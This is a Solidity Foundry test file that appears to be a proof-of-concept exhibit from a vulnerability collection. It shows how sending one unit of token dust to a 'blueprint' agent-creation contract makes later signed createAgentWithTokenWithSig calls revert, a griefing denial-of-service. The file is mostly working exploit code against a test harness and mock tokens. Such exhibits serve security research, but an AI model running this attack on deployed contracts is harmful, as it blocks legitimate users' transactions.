// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9117_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        _protocol(address(blueprint));
        _setupPayment();

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        _victim(victim);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Probe before: legitimate signed createAgentWithTokenWithSig succeeds
        bytes memory dataBefore = _buildSignedCall(pk, bytes32(uint256(1)));
        vm.prank(victim);
        (bool okBefore,) = _probe("signedCreateAgent", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attacker dusts blueprint
        address attacker = address(0xBEEF);
        _attacker(attacker);
        mockToken.mint(attacker, 1);
        vm.prank(attacker);
        mockToken.transfer(address(blueprint), 1);

        // Probe after: fresh signed call should revert if vulnerable
        bytes memory dataAfter = _buildSignedCall(pk, bytes32(uint256(2)));
        vm.prank(victim);
        (bool okAfter,) = _probe("signedCreateAgent", address(blueprint), dataAfter);
        assertFalse(okAfter, "dust did not brick signed createAgent");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _buildSignedCall(uint256 pk, bytes32 projectId)
        private
        view
        returns (bytes memory)
    {
        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        return abi.encodeWithSelector(
            blueprint.createAgentWithTokenWithSig.selector,
            projectId,
            base64Proposal,
            address(0),
            serverURL,
            address(mockToken),
            sig
        );
    }
}
